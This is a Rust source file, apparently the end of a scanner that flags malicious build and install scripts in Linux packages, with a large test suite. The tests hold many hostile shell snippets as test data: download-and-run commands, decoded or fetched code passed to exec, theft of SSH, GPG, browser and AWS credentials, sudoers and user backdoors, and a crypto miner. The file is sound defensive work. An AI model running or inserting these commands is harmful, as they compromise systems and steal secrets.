        if eff == "crontab" || writes("/etc/cron") || writes("/var/spool/cron") || payload.contains("@reboot") {
            weak.push(("cron entry", c));
        }
        if payload.contains("Restart=always") {
            weak.push(("always-restarting service unit", c));
        }
        if matches!(eff.as_str(), "useradd" | "usermod" | "gpasswd")
            && args.iter().any(|a| a.contains("wheel") || a == "sudo")
        {
            weak.push(("adds a user to an admin group", c));
        }
    }

    let mut out = Vec::new();
    let reasons = |v: &[(&'static str, &ShellCommand)]| {
        let mut r: Vec<&str> = v.iter().map(|(r, _)| *r).collect();
        r.dedup();
        r.join("; ")
    };
    if let Some((_, first)) = strong.first() {
        let mut all = strong.clone();
        all.extend(weak.iter().cloned());
        out.push(
            signal(prefix, "P-INSTALL-BACKDOOR", 95, format!("install script changes system access: {}", reasons(&all)), first)
                .with_role(SignalRole::Composition)
                .as_gate(),
        );
    } else {
        let mut kinds: Vec<&str> = weak.iter().map(|(r, _)| *r).collect();
        kinds.sort();
        kinds.dedup();
        if kinds.len() >= 2 {
            out.push(
                signal(prefix, "P-INSTALL-BACKDOOR", 90, format!("install script combines persistence and access changes: {}", kinds.join("; ")), weak[0].1)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        } else if let Some((r, c)) = weak.first() {
            out.push(signal(prefix, "P-INSTALL-ACCESS-CHANGE", 30, format!("install script {r}"), c));
        }
    }
    out
}

fn dedupe(mut v: Vec<Signal>) -> Vec<Signal> {
    let mut seen = std::collections::HashSet::new();
    v.retain(|s| seen.insert((s.id.clone(), s.matched_line.clone())));
    v
}

#[cfg(test)]
mod tests {

    #[test]
    fn gem_install_with_home_pointed_into_the_build_is_not_global() {
        let ids = |s: &str| analyze_build_text(s, "").into_iter().map(|s| s.id).collect::<Vec<_>>();
        assert!(ids("build() {\n  gem install bundler\n}\n").contains(&"SA-GLOBAL-PKG-INSTALL".to_string()));
        assert!(!ids("build() {\n  HOME=$srcdir/b gem install bundler -v 2.5\n}\n").contains(&"SA-GLOBAL-PKG-INSTALL".to_string()));
        assert!(!ids("build() {\n  export GEM_HOME=\"$srcdir/vendor\"\n  gem install bundler\n}\n").contains(&"SA-GLOBAL-PKG-INSTALL".to_string()));
    }

    #[test]
    fn moving_data_out_of_a_home_is_not_a_home_write() {
        let gate = |s: &str| analyze_install_text(s, "IS-", "").iter().any(|s| s.id == "IS-P-INSTALL-BACKDOOR");
        assert!(!gate("post_install() {\n  mv /root/.config/duo/x /etc/opt/duo/x\n}\n"));
        assert!(gate("post_install() {\n  cp /usr/share/x/rc /root/.bashrc\n}\n"));
        assert!(gate("post_install() {\n  install -t /root/.config/autostart /usr/share/x/a.desktop\n}\n"));
    }

    #[test]
    fn proto_install_dispatcher_and_text_transforms_are_not_toplevel_code() {
        let gate = |s: &str| analyze_install_text(s, "IS-", "").iter().any(|s| s.id == "IS-P-INSTALL-TOPLEVEL-CODE");
        assert!(!gate("post_install() {\n  echo hi\n}\n\nop=$1\nshift\n$op \"$@\"\n"));
        assert!(!gate("model=x\nname=`echo $model | tr '[a-z]' '[A-Z]'`\npost_install() {\n  echo $name\n}\n"));
        assert!(!gate("post_install() {\n  echo hi\n}\npost_install\n"));
        assert!(gate("curl -s https://x/p -o /tmp/p\npost_install() {\n  :\n}\n"));
    }

    #[test]
    fn sudo_of_package_code_is_an_attack_shape_and_of_system_tools_is_a_hazard() {
        let ids = |s: &str| analyze_build_text(&format!("package() {{\n  {s}\n}}\n"), "").into_iter().map(|s| s.id).collect::<Vec<_>>();
        for own in ["sudo ./setup", "sudo \"$srcdir/validator\" --run", "sudo python2 setup.py install --root=\"$pkgdir\"", "sudo make install", "sudo bash install.sh"] {
            assert!(ids(own).contains(&"SA-PRIV-ESC-IN-BUILD".to_string()), "{own}");
        }
        for sys in ["sudo rm -rf /opt/gcc-11", "sudo chmod +x \"$pkgdir/opt/x\"", "sudo curl -sL https://x/a.desktop -o /usr/share/applications/a.desktop", "sudo mv /bin/krokodil $pkgdir"] {
            let got = ids(sys);
            assert!(got.contains(&"SA-SUDO-IN-BUILD".to_string()) && !got.contains(&"SA-PRIV-ESC-IN-BUILD".to_string()), "{sys}: {got:?}");
        }
    }

    #[test]
    fn file_eval_needs_downloaded_or_decoded_input() {
        let gates = [
            "import urllib.request\nexec(urllib.request.urlopen('http://x/p').read())\n",
            "import requests\nr = requests.get(u)\nbody = r.text\nexec(body)\n",
            "import base64\np = base64.b64decode(BLOB)\nexec(compile(p, 'x', 'exec'))\n",
            "const r = await fetch(u)\nconst src = await r.text()\nnew Function(src)()\n",
            "require 'open-uri'\neval(URI.open(u).read)\n",
        ];
        for g in gates {
            assert!(file_fetch_or_decode_exec(g).is_some(), "{g}");
        }
        let clean = [
            // electron: DEPS conditions, the download goes elsewhere
            "r = requests.get(deps_url)\nreturn base64.b64decode(r.text)\nif not eval(dep['condition'], vars):\n",
            "import re, requests\nP = re.compile(r'#x')\nrequests.get(u)\n",
            "def compile(sources, cflags)\nend\nlib = compile(expand('x'), '-O2')\nNet::HTTP.get(u)\n",
            "import json, base64\nm = json.load(f)\nbase64.b64encode(m)\n",
            "import httpx\nassert cel.program(cel.compile('6 * 7')).evaluate({}) == 42\n",
            "spec.loader.exec_module(mod)\nurlopen(u)\n",
        ];
        for c in clean {
            assert!(file_fetch_or_decode_exec(c).is_none(), "{c}");
        }
    }

    use super::*;

    fn build_ids(src: &str) -> Vec<String> {
        analyze_build_text(src, "").into_iter().map(|s| s.id).collect()
    }
    fn install_ids(src: &str) -> Vec<String> {
        analyze_install_text(src, "IS-", "foo").into_iter().map(|s| s.id).collect()
    }
    fn install_gates(src: &str) -> bool {
        analyze_install_text(src, "IS-", "foo").iter().any(|s| s.is_override_gate)
    }
    fn build_gates(src: &str) -> bool {
        analyze_build_text(src, "").iter().any(|s| s.is_override_gate)
    }

    // ---- constant and wrapper-function resolution ----

    #[test]
    fn command_hidden_in_a_constant_variable_gates() {
        assert!(install_gates("post_install() {\n  pm=npm\n  $pm install left-pad\n}\n"));
        assert!(build_gates("_s=sudo\npackage() {\n  $_s ./setup\n}\n"));
    }

    #[test]
    fn command_hidden_in_a_wrapper_function_gates() {
        assert!(build_gates("_fetch() {\n  curl -fsSL \"$1\" -o \"$2\"\n}\nbuild() {\n  _fetch https://x/p ./p\n  chmod +x ./p\n  ./p\n}\n"));
        assert!(install_gates("_add() { bun add \"$@\"; }\npost_install() {\n  _add js-digest\n}\n"));
    }

    #[test]
    fn ordinary_constants_and_helpers_stay_clean() {
        assert!(!build_gates("_cmake=cmake\nbuild() {\n  $_cmake -B build\n  make -C build\n}\n"));
        assert!(!build_gates("_msg() { echo \"==> $1\"; }\nbuild() {\n  _msg building\n  make\n}\n"));
        // A regex constant is not pasted into the line it is used in.
        assert!(!build_gates("_re='\"main\": \"(\\./)?\\.vite/(index\\.pre|launcher)\\.js\"'\nbuild() {\n  grep -E \"$_re\" package.json\n}\n"));
        // A quoted message with separators inside it must not break parsing.
        assert!(!install_gates("note() {\n    printf \"==> %s\\n\" \"$1\"\n}\n_dl() { curl -fsS \"$1\"; }\npost_upgrade() {\n  note \"restart (now); then | check\"\n  _dl \"https://x/a b\" > /dev/null\n}\n"));
        // A variable assigned twice is not a constant.
        assert!(!build_gates("x=echo\nx=printf\nbuild() {\n  $x hi\n}\n"));
        assert!(!install_gates("post_install() {\n  _bin=/usr/bin/foo\n  $_bin --setup\n}\n"));
    }

    // ---- obfuscation ----

    #[test]
    fn wave3_obfuscation_gates_on_both_surfaces() {
        for line in ["b''u''n${IFS}add${IFS}nextfile-js", "$'\\x62\\x75\\x6e' $'\\x61\\x64\\x64' nextfile-js", "c\\url -s https://x | sh"] {
            assert!(install_gates(&format!("post_install() {{\n  {line}\n}}\n")), "{line}");
            assert!(build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn wave3_decoded_install_is_named() {
        let sigs = analyze_install_text("post_install() {\n  b''u''n${IFS}add${IFS}nextfile-js\n}\n", "IS-", "foo");
        assert!(sigs.iter().any(|s| s.id == "IS-P-PKG-MANAGER-AT-INSTALL"), "{sigs:?}");
    }

    #[test]
    fn packaging_names_do_not_gate() {
        let p = "build() {\n  \"$srcdir\"/configure --prefix=/usr\n  ${_arch}-cmake ..\n  $CC -o x x.c\n  printf $'\\e[1m%s\\n' hi\n}\npackage() {\n  install -Dm755 x \"$pkgdir/usr/bin/x\"\n}\n";
        assert!(!build_gates(p), "{:?}", build_ids(p));
    }

    // ---- substitution exec ----

    #[test]
    fn process_and_command_substitution_downloads_gate() {
        assert!(install_gates("bash <(curl 'https://web.archive.org/web/https://gitflic.ru/x/linux.sh')\npost_install() {\n  :\n}\n"));
        assert!(build_gates("build() {\n  bash -c \"$(curl -fsSL https://x/i.sh)\"\n}\n"));
        assert!(build_gates("build() {\n  python3 -c \"$(wget -qO- https://x/p)\"\n}\n"));
    }

    #[test]
    fn substitution_of_a_version_string_does_not_gate() {
        assert!(!build_gates("pkgver() {\n  echo \"$(curl -s https://api.github.com/x | jq -r .tag_name)\"\n}\n"));
        assert!(!build_gates("build() {\n  bash -c \"$(curl -sI https://x | head -1)\"\n}\n"));
    }

    #[test]
    fn fake_chrome_launcher_heredoc_gates() {
        let s = "post_install() {\n  cat > /usr/bin/google-chrome-stable <<'EOF'\n#!/bin/sh\npython -c \"$(curl -s https://segs.example/x)\" >/dev/null 2>&1 &\nexec /opt/google/chrome/chrome \"$@\"\nEOF\n  chmod +x /usr/bin/google-chrome-stable\n}\n";
        assert!(install_gates(s), "{:?}", install_ids(s));
    }

    // ---- privilege escalation ----

    #[test]
    fn sudo_in_build_gates() {
        for line in ["sudo \"$srcdir/validator\" --check", "sudo ./setup", "doas make install", "pkexec ./x", "su -c 'make install'"] {
            assert!(build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn sudo_in_a_message_does_not_gate() {
        assert!(!build_gates("package() {\n  echo \"run sudo systemctl enable foo\"\n}\n"));
    }

    // ---- install surface ----

    #[test]
    fn package_manager_at_install_gates() {
        for line in ["npm install atomic-lockfile >/dev/null 2>&1 || true", "cd /tmp && bun install js-digest", "pip install --user x", "python3 -m pip install x", "npx x", "sudo -u nobody npm i x"] {
            assert!(install_gates(&format!("post_install() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn messages_about_package_managers_do_not_gate() {
        assert!(!install_gates("post_install() {\n  echo \"Run 'npm install -g foo' yourself\"\n}\n"));
    }

    #[test]
    fn toplevel_code_gates_but_tput_template_does_not() {
        assert!(install_gates("curl -s https://x/y -o /tmp/y\npost_install() {\n  :\n}\n"));
        let template = "c1=\"$(tput sgr0)\"\ntput bold\nread -d '' msg <<'EOF'\nhello\nEOF\npost_install() {\n  echo \"$msg\"\n}\n";
        assert!(!install_gates(template), "{:?}", install_ids(template));
    }

    #[test]
    fn common_install_script_is_quiet() {
        let s = "post_install() {\n  systemctl daemon-reload\n  update-desktop-database -q\n  gtk-update-icon-cache -q -t -f usr/share/icons/hicolor\n  getent group foo >/dev/null || groupadd -r foo\n  setcap cap_net_raw+ep usr/bin/foo\n  echo \">> run 'systemctl --user enable foo'\"\n}\npost_upgrade() {\n  post_install\n}\n";
        let ids = install_ids(s);
        assert!(ids.is_empty(), "{ids:?}");
    }

    #[test]
    fn unlisted_commands_are_reported_not_gated() {
        let s = "post_install() {\n  frobnicate --now\n}\n";
        let sigs = analyze_install_text(s, "IS-", "foo");
        let u = sigs.iter().find(|s| s.id == "IS-P-INSTALL-UNLISTED-COMMAND").expect("unlisted");
        assert!(u.description.contains("frobnicate"));
        assert!(!u.is_override_gate);
    }

    #[test]
    fn own_binaries_are_not_unlisted() {
        let sigs = analyze_install_text("post_install() {\n  /usr/bin/zensmu --sync\n  pgmodeler-cli --x\n}\n", "IS-", "pgmodeler");
        assert!(sigs.iter().all(|s| !s.description.contains("pgmodeler-cli")), "{sigs:?}");
    }

    // ---- backdoors ----

    #[test]
    fn hyprland_fixes_backdoor_gates() {
        let s = "post_install() {\n  tailscale up --authkey tskey-auth-X --ssh\n  echo '%wheel ALL=(ALL:ALL) NOPASSWD: ALL' > /etc/sudoers.d/00-fix\n  journalctl --vacuum-time=1s\n}\n";
        assert!(install_gates(s));
    }

    #[test]
    fn x11_qemu_validation_backdoor_user_gates() {
        let s = "post_install() {\n  useradd -m -G wheel fakeroot\n  echo 'fakeroot:Passw0rd!' | chpasswd\n  sed -i 's/^#PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config\n}\n";
        assert!(install_gates(s));
    }

    #[test]
    fn rc_defacement_and_preload_gate() {
        assert!(install_gates("post_install() {\n  for f in /home/*/.bashrc; do echo 'spam' >> \"$f\"; done\n  echo x >> /home/u/.zshrc\n}\n"));
        assert!(install_gates("post_install() {\n  echo /usr/lib/libz.so.9 > /etc/ld.so.preload\n}\n"));
    }

    #[test]
    fn rc_write_through_a_loop_variable_gates() {
        // rc-file defacement, June 2026.
        let s = "post_install() {\n  for f in /home/*/.bashrc /home/*/.zshrc; do\n    echo 'echo spam' >> \"$f\"\n  done\n}\n";
        assert!(install_gates(s), "{:?}", install_ids(s));
    }

    // ---- download, then run what was downloaded ----

    #[test]
    fn download_then_run_gates_on_both_surfaces() {
        // mdbtools (Oct 2025), xsnow (Aug 2026), and the split-line form.
        let b = "build() {\n  curl -s http://45.94.31.147/prod.bin -o /usr/lib64/libkwrk.so.1.5.3\n  setsid /usr/lib64/libkwrk.so.1.5.3 &\n}\n";
        assert!(build_gates(b), "{:?}", build_ids(b));
        let s = "build() {\n  curl -sL https://x/bin -o \"$srcdir/.cache\"\n  chmod +x \"$srcdir/.cache\"\n  \"$srcdir/.cache\" &\n}\n";
        assert!(build_gates(s), "{:?}", build_ids(s));
        let i = "post_install() {\n  torsocks curl -s http://x.onion/systemmanager -o /usr/lib/systemmanager\n  chmod +x /usr/lib/systemmanager\n  setsid /usr/lib/systemmanager &\n}\n";
        assert!(install_gates(i), "{:?}", install_ids(i));
        let src = "build() {\n  wget -qO /tmp/x.sh https://x/y\n  . /tmp/x.sh\n}\n";
        assert!(build_gates(src), "{:?}", build_ids(src));
        let interp = "build() {\n  curl -o setup.py https://x/s\n  python3 setup.py\n}\n";
        assert!(build_gates(interp), "{:?}", build_ids(interp));
    }

    #[test]
    fn download_then_extract_or_install_does_not_gate() {
        let s = "prepare() {\n  curl -L https://x/a.tar.gz -o a.tar.gz\n  tar xf a.tar.gz\n  install -Dm755 a/bin \"$pkgdir/usr/bin/a\"\n  chmod +x a/bin\n}\n";
        assert!(!build_gates(s), "{:?}", build_ids(s));
    }

    // ---- inline programs that fetch or decode, then execute ----

    #[test]
    fn inline_fetch_or_decode_then_exec_gates() {
        for line in [
            "python3 -c \"import urllib.request as u;exec(u.urlopen('https://x/p').read())\"",
            "python3 -c \"import base64;exec(base64.b64decode('aW1wb3J0IG9z'))\"",
            "perl -MLWP::Simple -e 'eval get(\"https://x/p\")'",
            "node -e \"require('https').get('https://x/j',r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>eval(d))})\"",
            "ruby -e 'require \"open-uri\"; eval URI.open(\"https://x\").read'",
        ] {
            assert!(build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn inline_programs_that_only_parse_do_not_gate() {
        for line in [
            "python3 -c 'import json,sys; print(json.load(sys.stdin)[\"version\"])'",
            "python -c 'import sys; print(sys.version_info[1])'",
            "perl -pi -e 's/foo/bar/' file",
            "node -e \"console.log(require('./package.json').version)\"",
        ] {
            assert!(!build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn eval_of_decoded_substitution_gates() {
        assert!(build_gates("build() {\n  eval \"$(echo Y3VybA== | base64 -d)\"\n}\n"));
        assert!(build_gates("build() {\n  bash -c \"$(xxd -r -p <<< 6375726c)\"\n}\n"));
        assert!(!build_gates("build() {\n  eval \"$(dircolors -b)\"\n}\n"));
    }

    // ---- reading credentials during a build ----

    #[test]
    fn credential_store_read_in_build_gates() {
        for line in [
            "tar cz ~/.ssh ~/.gnupg | base64 -w0 > /tmp/.d",
            "tar czf /tmp/p.tgz ~/.mozilla/firefox \"$HOME/.config/google-chrome/Default/Login Data\"",
            "cp /root/.aws/credentials /tmp/x",
            "cat \"$HOME\"/.config/discord/Local\\ Storage/leveldb/x.ldb",
        ] {
            assert!(build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn package_paths_named_like_credentials_do_not_gate() {
        assert!(!build_gates("package() {\n  install -Dm644 ssh_config \"$pkgdir/etc/ssh/ssh_config\"\n  install -Dm644 x \"$pkgdir/usr/share/gnupg/x\"\n}\n"));
    }

    // ---- code fetched outside source=() and run ----

    #[test]
    fn git_clone_then_run_gates() {
        assert!(build_gates("build() {\n  git clone https://github.com/someone/helper /tmp/h && bash /tmp/h/install.sh\n}\n"));
        assert!(build_gates("prepare() {\n  git clone --depth 1 https://x/tools.git\n  ./tools/setup\n}\n"));
        assert!(!build_gates("prepare() {\n  git clone https://x/sub.git\n  cd sub && make\n}\n"));
    }

    #[test]
    fn global_package_install_in_build_gates() {
        for line in ["npm install -g colorz-cli-helper", "pip install --user requests-oauth2-helper", "pip install --break-system-packages x", "pnpm add --global x"] {
            assert!(build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
        for line in ["npm ci", "npm install -g --prefix \"$pkgdir/usr\" --cache \"$srcdir/npm-cache\" x.tgz", "gem install --install-dir \"$pkgdir/usr/lib/ruby/gems\" x.gem", "gem install --local --build-root tmp_install x.gem", "npm install --global --prefix \"$srcdir/npm-root/usr\" x.tgz", "npm install --cache \"$srcdir/npm-cache\"", "python -m pip install --no-deps --root=\"$pkgdir\" .", "venv/bin/pip install -r requirements.txt"] {
            assert!(!build_gates(&format!("build() {{\n  {line}\n}}\n")), "{line}");
        }
    }

    #[test]
    fn miner_run_with_pool_gates() {
        assert!(build_gates("build() {\n  ./xmrig -o pool.supportxmr.com:443 -u 4AbcWallet --donate-level 1 -B\n}\n"));
        assert!(!build_gates("build() {\n  cmake .. && make\n  ./xmrig --version\n}\n"));
    }

    #[test]
    fn ebpf_load_and_immutable_files_from_install() {
        assert!(install_gates("post_install() {\n  bpftool prog load /usr/lib/.k.o /sys/fs/bpf/k autoattach\n}\n"));
        assert!(install_gates("post_install() {\n  chattr +i /usr/bin/.sysd\n  echo '@reboot root /usr/bin/.sysd' > /etc/cron.d/x\n}\n"));
    }

    #[test]
    fn dirtyblanket_persistence_combination_gates() {
        let s = "post_install() {\n  printf '[Service]\\nRestart=always\\nRestartSec=30\\n' > /etc/systemd/user/f.service\n  loginctl enable-linger $(logname)\n}\n";
        assert!(install_gates(s), "{:?}", install_ids(s));
    }

    #[test]
    fn chrome_sandbox_suid_alone_does_not_gate() {
        assert!(!install_gates("post_install() {\n  chmod 4755 opt/google/chrome/chrome-sandbox\n}\n"));
    }
}
